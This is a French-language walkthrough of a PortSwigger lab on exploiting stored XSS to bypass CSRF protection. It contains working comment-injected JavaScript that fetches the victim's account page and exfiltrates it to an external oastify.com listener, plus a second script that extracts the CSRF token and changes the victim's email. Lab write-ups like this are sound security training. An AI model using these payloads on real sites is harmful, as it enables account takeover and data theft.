---
icon: code
---

# XSS pour contourner les défenses CSRF

### Exploiting XSS to bypass CSRF defenses

{% embed url="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-csrf" %}

Ce laboratoire contient une vulnérabilité XSS stockée dans la fonctionnalité de commentaires du blog. L’objectif est d’exploiter cette vulnérabilité pour dérober le token CSRF d’un utilisateur qui consulte les commentaires, puis s’en servir pour modifier l’adresse e-mail de ce compte. Vous pouvez vous connecter avec les identifiants suivants : `wiener:peter`.

* Il existe un champ sur la page permettant de mettre à jour l’e-mail.

<figure><img src="../../.gitbook/assets/image (409).png" alt=""><figcaption></figcaption></figure>

* Il existe un champ sur la page permettant de mettre à jour l’e-mail.
* En interceptant la requête de mise à jour on observe les paramètres (exemple) :
  * `email=test%40jord4n.pro`
  * `csrf=bChKCyNxiyBR5opUEioECjC9Trutjqyg`

<figure><img src="../../.gitbook/assets/image (410).png" alt=""><figcaption></figcaption></figure>

Stratégie:

<figure><img src="../../.gitbook/assets/image (411).png" alt=""><figcaption></figcaption></figure>

1. Publier un commentaire contenant un script qui, lorsque la page est vue par la victime, récupère le HTML de la page de compte (`/my-account`) en utilisant une requête synchrone ou asynchrone.
2. Exfiltrer ce HTML vers un serveur d’écoute contrôlé (en l’encodant en base64 si souhaité).
3. Récupérer côté attaquant le token CSRF et, à partir d’un second script exécuté dans le contexte de la victime, effectuer une requête POST vers `/my-account/change-email` en fournissant à la fois la nouvelle adresse et le token CSRF récupéré — la requête utilisera le cookie de session de la victime puisque le script s’exécute dans son navigateur.

Exfiltration du code source de la page de compte vers un serveur d’écoute (encodé en Base64) :

```javascript
<script>
    var req = new XMLHttpRequest();
    req.open("GET", "/my-account", false);
    req.send();
    var response = req.responseText;
    var req2 = new XMLHttpRequest();
    req2.open('GET', "https://402aywltdrxv6ewnncppwgdf76dx1npc.oastify.com?response=" + btoa(response));
    req2.send();
</script>
```

<figure><img src="../../.gitbook/assets/image (412).png" alt=""><figcaption></figcaption></figure>

Résultat observé:

* Sur notre infrastructure d’écoute deux requêtes contenant le HTML encodé en base64.

<figure><img src="../../.gitbook/assets/image (413).png" alt=""><figcaption></figcaption></figure>

* Après décodage, le HTML contient bien les informations du compte : nom d’utilisateur `administrator`, l’e-mail actuel, et le token CSRF dans un champ `input` (ex. `name="csrfa" value="cmqvVFqntB52GNDWvd7VeQjoiAtHfa8M"` dans l’exemple fourni).

<figure><img src="../../.gitbook/assets/image (414).png" alt=""><figcaption></figcaption></figure>

```html
<div id=account-content>
    <p>Your username is: administrator</p>
    <p>Your email is: <span id="user-email">admin@normal-user.net</span></p>
        <form class="login-form" name="change-email-form" action="/my-account/change-email" method="POST">
            <label>Email</label>
            <input required type="email" name="email" value="">
            <input required type="hidden" name="csrfa" value="cmqvVFqntB52GNDWvd7VeQjoiAtHfa8M">
            <button class='button' type='submit'> Update email </button>
        </form>
</div>
```

Récupération du token CSRF depuis le HTML et soumission d’un changement d’e-mail (POST) :

```javascript
<script>
var req = new XMLHttpRequest();
req.open("GET", "/my-account", false);
req.send();
var response = req.responseText;
var csrf_token = (response.match(/name="csrf" value="(.*?)"/)||[])[1];
var req2 = new XMLHttpRequest();
req2.open('POST', '/my-account/change-email', true);
req2.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
var data = "email=" + encodeURIComponent("pwned@pwned.com") + "&csrf=" + encodeURIComponent(csrf_token);
req2.send(data);
</script>
```
